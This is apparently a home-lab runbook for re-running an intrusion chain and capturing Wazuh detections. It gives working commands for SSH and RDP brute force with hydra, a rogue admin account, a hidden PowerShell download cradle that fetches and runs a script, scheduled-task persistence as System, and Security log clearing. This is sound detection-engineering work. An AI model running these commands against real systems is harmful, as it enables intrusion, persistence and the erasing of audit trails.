# 2. Attack runbook (scenarios 5-10)

My setup and commands for re-running the intrusion chain. After each run I pull the alert
data from the Wazuh indexer and write it into the matching file in `detections/`.

## #5. SSH brute force with a successful login (completed 2026-12-17)
On LINUX-EP I create a disposable account.
```bash
sudo useradd -m victim
echo 'victim:Password123!' | sudo chpasswd
```
From the attacker, with `Password123!` as the last line of `pass.txt`.
```bash
hydra -l victim -P ~/pass.txt -t 4 ssh://192.168.64.4
```
Cleanup: `sudo userdel -r victim`

## #6. RDP brute force (completed 2026-12-17)
On WIN11, in an admin PowerShell, I enable RDP and logon auditing.
```powershell
Set-ItemProperty 'HKLM:\System\CurrentControlSet\Control\Terminal Server' -Name fDenyTSConnections -Value 0
Enable-NetFirewallRule -DisplayGroup "Remote Desktop"
auditpol /set /subcategory:"Logon" /success:enable /failure:enable
net accounts /lockoutthreshold:0
```
From LINUX-EP, the pivot host, which needs `hydra`, `freerdp2-x11` and `xvfb`.
```bash
hydra -l labuser -P pass.txt -t 1 rdp://192.168.64.3
xvfb-run xfreerdp /v:192.168.64.3 /u:labuser /p:'Password123!' /cert:ignore   # interactive session (logon type 10)
```
Cleanup: `net user labuser /delete`, set `fDenyTSConnections` back to 1, disable the Remote Desktop firewall group, `net accounts /lockoutthreshold:10`

## #7. Rogue local admin (completed 2026-12-17)
On WIN11, admin PowerShell.
```powershell
net user hacker Password123! /add
net localgroup administrators hacker /add
```
Cleanup: `net user hacker /delete`

## #8. PowerShell download cradle (completed 2026-12-17)
I host a harmless payload on LINUX-EP.
```bash
echo 'Write-Output "[lab] payload executed on $env:COMPUTERNAME as $(whoami)"' > update.ps1
python3 -m http.server 8080
```
Then on WIN11.
```powershell
powershell -nop -w hidden -c "IEX(New-Object Net.WebClient).DownloadString('http://192.168.64.4:8080/update.ps1')"
```

## #9. Scheduled-task persistence (completed 2026-12-17)
On WIN11, admin PowerShell.
```powershell
schtasks /create /tn UpdateCheck /tr "powershell -w hidden -c calc.exe" /sc onlogon /ru System
```
Cleanup: `schtasks /delete /tn UpdateCheck /f`

## #10. Event log clearing (completed 2026-12-17)
On WIN11, admin PowerShell.
```powershell
wevtutil cl Security
```
Clearing the Security log generates Event 1102, so the clear itself is logged.
